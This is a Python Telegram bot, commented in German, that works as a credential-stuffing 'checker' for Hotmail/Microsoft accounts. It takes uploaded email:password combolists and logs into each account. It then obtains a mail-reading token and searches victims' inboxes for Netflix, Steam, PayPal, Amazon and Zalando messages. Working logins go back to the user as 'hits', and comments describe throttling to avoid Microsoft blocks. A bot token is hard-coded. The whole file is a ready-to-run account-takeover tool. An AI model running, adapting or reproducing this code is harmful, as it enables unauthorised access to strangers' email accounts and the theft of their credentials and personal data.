import os
import io
import re
import json
import time
import uuid
import sqlite3
import secrets
import threading
import urllib.request
import requests
import pycountry
from datetime import datetime
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor
from fastapi import FastAPI, Request

# ==========================================
# DEINE DATEN
# ==========================================
BOT_TOKEN = "9047443624:AAHC7YDdsOT5AKzJviUwZkYP1Tj8NR2piFk"
OWNER_TG_ID = 9237076272
RENDER_URL = "https://teli-bot-dpoa.onrender.com"

app = FastAPI()

def get_db():
    conn = sqlite3.connect("checker.db", timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER, 
            email TEXT, password TEXT, extra TEXT, created_at TEXT)""")

def tg_api(method, payload=None, files=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            return requests.post(url, data=payload, files=files, timeout=30).json()
        else:
            data = json.dumps(payload).encode()
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
    except: return {}

def tg_send_msg(chat_id, text, kb=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("sendMessage", payload)

def tg_edit_msg(chat_id, message_id, text, kb=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("editMessageText", payload)

def tg_send_file(chat_id, filepath, caption=""):
    if not os.path.exists(filepath): return
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except: pass

def make_bar(pct):
    filled = int(pct / 10)
    return "🟩" * filled + "⬜️" * (10 - filled)

def get_country_info(code):
    if not code: return "🌍", "Unknown"
    try:
        c = pycountry.countries.get(alpha_2=code.strip().upper())
        if c:
            flag = "".join(chr(0x1F1E6 + ord(ch) - ord("A")) for ch in c.alpha_2)
            return flag, c.name
    except: pass
    return "🌍", code

# ==========================================
# HOTMAIL CHECK (LOGIK AUS INBOXER.PY)
# ==========================================
LOGIN_URL = ('https://login.live.com/oauth20_authorize.srf'
             '?client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf'
             '&scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en')

def check_hotmail(e, p):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})
    try:
        # 1. Form holen
        r = session.get(LOGIN_URL, timeout=10)
        t = r.text
        sf = (re.search(r'value=\\"(.+?)\\"',t,re.S) or re.search(r'value="(.+?)"',t,re.S) or re.search(r"sFTTag:'(.+?)'",t,re.S))
        up = (re.search(r'"urlPost":"(.+?)"',t,re.S) or re.search(r'<form.*?action="(.+?)"',t,re.S))
        if not sf or not up: return {"status": "BAD"}
        
        url_post = up.group(1).replace('&amp;','&')
        sfttag = sf.group(1)
        
        # 2. Posten (Login)
        data = {'login':e,'loginfmt':e,'passwd':p,'PPFT':sfttag}
        r2 = session.post(url_post, data=data, allow_redirects=True, timeout=10)
        frag = parse_qs(urlparse(r2.url).fragment)
        if not frag.get('access_token'): return {"status": "BAD"}
        
        # 3. Token für Graph/Profil holen
        token_url = 'https://login.live.com/oauth20_authorize.srf?client_id=0000000048170EF2&response_type=token&scope=https://graph.microsoft.com/User.Read%20https://graph.microsoft.com/Mail.Read&redirect_uri=https://login.live.com/oauth20_desktop.srf&prompt=none'
        r3 = session.get(token_url, timeout=10)
        tok = parse_qs(urlparse(r3.url).fragment).get('access_token',[None])[0]
        if not tok: return {"status": "BAD"}
        
        # 4. Profil abrufen (Name, Land)
        country, name = "Unknown", "Unknown"
        r4 = session.get('https://graph.microsoft.com/v1.0/me', headers={'Authorization':f'Bearer {tok}'}, timeout=10)
        if r4.status_code == 200:
            d = r4.json()
            country = d.get('country', 'Unknown') or 'Unknown'
            name = d.get('displayName', 'Unknown') or 'Unknown'
            
        flag, country_name = get_country_info(country)
        
        # 5. Suche nach Keywords (Netflix, Steam, etc.)
        keywords = ['Netflix', 'Steam', 'PayPal', 'Amazon', 'Zalando']
        hits = []
        for kw in keywords:
            try:
                r5 = session.get(f'https://graph.microsoft.com/v1.0/me/messages?$search="subject:{kw}"&$select=subject&$top=10', headers={'Authorization':f'Bearer {tok}'}, timeout=10)
                if r5.status_code == 200:
                    cnt = len(r5.json().get('value', []))
                    if cnt > 0: hits.append(f"{kw}: {cnt}")
            except: pass
            
        return {
            "status": "HIT" if hits else "VALID",
            "email": e, "password": p, "name": name, "country": country_name, 
            "flag": flag, "services": hits
        }
    except Exception:
        return {"status": "BAD"}

# ==========================================
# JOB LOGIK
# ==========================================
ACTIVE_JOBS = {}

def run_job(job_id, tg_id, accounts, status_msg_id):
    ACTIVE_JOBS[job_id] = {"stop": False, "stats": {"checked": 0, "hits": 0, "errors": 0}, "start_time": time.time()}
    hits_file = f"hits_{job_id}_hotmail.txt"
    
    with open(hits_file, "w", encoding="utf-8") as f:
        f.write("Erstellt von Verkäufer119 Coder Er ist zurück euer Abi\n\n")

    def worker(e, p):
        if ACTIVE_JOBS[job_id]["stop"]: return
        time.sleep(0.5) # Delay gegen Microsoft Block!
        
        res = check_hotmail(e, p)
        status = res.get("status")
        
        with threading.Lock():
            ACTIVE_JOBS[job_id]["stats"]["checked"] += 1
            if status in ["HIT", "VALID"]:
                ACTIVE_JOBS[job_id]["stats"]["hits"] += 1
                svcs = ",".join(res.get("services", [])) if res.get("services") else "None"
                line = f"{e}:{p} | {res['flag']} {res['country']} | {res['name']} | {svcs}"
                
                with open(hits_file, "a", encoding="utf-8") as f: 
                    f.write(line + "\n")
                with get_db() as c:
                    c.execute("INSERT INTO hits (tg_id, email, password, extra, created_at) VALUES (?,?,?,?,?)", 
                              (tg_id, e, p, svcs, datetime.utcnow().isoformat()))
            else:
                ACTIVE_JOBS[job_id]["stats"]["errors"] += 1

    with ThreadPoolExecutor(max_workers=10) as ex: # Wenige Threads wegen Block-Gefahr
        futs = [ex.submit(worker, e, p) for e, p in accounts]
        last_update = time.time()
        
        while any(not f.done() for f in futs):
            time.sleep(1)
            
            if ACTIVE_JOBS[job_id]["stop"]:
                s = ACTIVE_JOBS[job_id]["stats"]
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🛑 <b>CHECK GESTOPPT</b> ║\n"
                    "╚══════════════════════╝\n\n"
                    "📊 <b>Ergebnis:</b>\n"
                    f"✅ <b>Checked:</b> {s['checked']:,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
                    "📁 <i>Sende Hits-Datei...</i>"
                )
                if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
                tg_send_file(tg_id, hits_file, caption=f"🎯 Hotmail Hits | {s['hits']} Hits")
                break
                
            if time.time() - last_update > 5:
                last_update = time.time()
                s = ACTIVE_JOBS[job_id]["stats"]
                pct = (s["checked"] / len(accounts)) * 100 if accounts else 0
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                bar = make_bar(pct)
                
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🚀 <b>HOTMAIL CHECK</b> 🚀 ║\n"
                    "╚══════════════════════╝\n\n"
                    f"⏱️ <b>Laufzeit:</b> {elapsed} Sek\n\n"
                    f"{bar} <b>{pct:.0f}%</b>\n\n"
                    f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"🛑 <b>Errors:</b> {s['errors']}"
                )
                kb = [[{"text": "🛑 SOFORT STOPPEN", "callback_data": f"stop_{job_id}"}]]
                if status_msg_id: 
                    tg_edit_msg(tg_id, status_msg_id, text, kb)

    s = ACTIVE_JOBS[job_id]["stats"]
    if not ACTIVE_JOBS[job_id]["stop"]:
        elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
        text = (
            "╔══════════════════════╗\n"
            "║ ✅ <b>CHECK BEENDET</b> ║\n"
            "╚══════════════════════╝\n\n"
            "📊 <b>Finale Stats:</b>\n"
            f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
            f"🎯 <b>Hits:</b> {s['hits']}\n"
            f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
            "📁 <i>Sende finale Hits-Datei...</i>"
        )
        if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
        if s["hits"] > 0: 
            tg_send_file(tg_id, hits_file, caption=f"🎯 Finale Hotmail Hits | {s['hits']} Hits")
        
    del ACTIVE_JOBS[job_id]

# ==========================================
# TELEGRAM WEBHOOK
# ==========================================
USER_STATE = {}

@app.on_event("startup")
async def startup_event():
    init_db()
    webhook_url = f"{RENDER_URL}/webhook"
    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")
        print(f"Webhook gesetzt auf: {webhook_url}")
    except Exception as e: print(f"Fehler Webhook: {e}")

@app.post("/webhook")
async def telegram_webhook(request: Request):
    upd = await request.json()
    
    if "message" in upd:
        msg = upd["message"]; chat_id = msg["chat"]["id"]; text = msg.get("text", "")
        
        if text.startswith("/start") or text.startswith("/menu"):
            kb = [
                [{"text": "📂 Combolist laden", "callback_data": "upload"}],
                [{"text": "📊 Statistiken", "callback_data": "stats"}]
            ]
            menu_text = (
                "╔══════════════════════╗\n"
                "║ 👑 <b>TELI HOTMAIL</b> 👑 ║\n"
                "╚══════════════════════╝\n\n"
                "🟢 <b>System:</b> Online (Web-Login)\n"
                "🆔 <b>Owner:</b> Verkäufer119\n\n"
                "<i>Wähle eine Aktion aus dem Menü unten:</i>"
            )
            tg_send_msg(chat_id, menu_text, kb)
            
        elif text.startswith("/stats"):
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif "document" in msg:
            doc = msg["document"]; file_id = doc["file_id"]
            tg_send_msg(chat_id, "📥 Datei empfangen. Lade herunter...")
            try:
                f_res = tg_api("getFile", {"file_id": file_id}); f_path = f_res["result"]["file_path"]
                urllib.request.urlretrieve(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}", "temp_combo.txt")
                accounts = []
                with open("temp_combo.txt", "r", errors="ignore") as f:
                    for line in f:
                        if "@" in line and ":" in line:
                            parts = line.strip().split(":", 1)
                            if len(parts) == 2 and len(parts[0]) > 3 and len(parts[1]) > 0: 
                                accounts.append((parts[0].strip(), parts[1].strip()))
                                
                if not accounts: 
                    tg_send_msg(chat_id, "❌ Keine validen Accounts gefunden."); return {"ok": True}
                
                USER_STATE[chat_id] = {"accounts": accounts}
                
                text = (
                    "📁 <b>Datei analysiert!</b>\n\n"
                    f"✅ <b>{len(accounts):,}</b> valide Accounts.\n\n"
                    "╭──────────────────────╮\n"
                    "│ 🎯 <b>Starte Hotmail Check?</b> │\n"
                    "╰──────────────────────╯"
                )
                kb = [[{"text": "🚀 HOTMAIL CHECK STARTEN", "callback_data": "start_hotmail"}]]
                tg_send_msg(chat_id, text, kb)
            except Exception as e: 
                tg_send_msg(chat_id, f"❌ Fehler: {e}")
                
    elif "callback_query" in upd:
        cb = upd["callback_query"]; data = cb["data"]; chat_id = cb["message"]["chat"]["id"]
        
        if data == "upload":
            tg_send_msg(chat_id, "Schick mir einfach deine .txt Datei als Nachricht.")
            
        elif data == "stats":
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif data.startswith("stop_"):
            jid = data.split("_")[1]
            if jid in ACTIVE_JOBS:
                ACTIVE_JOBS[jid]["stop"] = True
                tg_send_msg(chat_id, f"🛑 Stop-Signal gesendet.")
            else:
                tg_send_msg(chat_id, "Job läuft nicht mehr.")
                
        elif data == "start_hotmail":
            if chat_id in USER_STATE:
                accounts = USER_STATE[chat_id]["accounts"]; del USER_STATE[chat_id]
                job_id = secrets.token_hex(3)
                res = tg_send_msg(chat_id, "⏳ Starte Hotmail Web-Login Check...")
                status_msg_id = res.get("result", {}).get("message_id")
                threading.Thread(target=run_job, args=(job_id, chat_id, accounts, status_msg_id)).start()
            else:
                tg_send_msg(chat_id, "Keine Accounts geladen.")
                
    return {"ok": True}

@app.get("/")
def read_root(): return {"status": "Bot is running"}
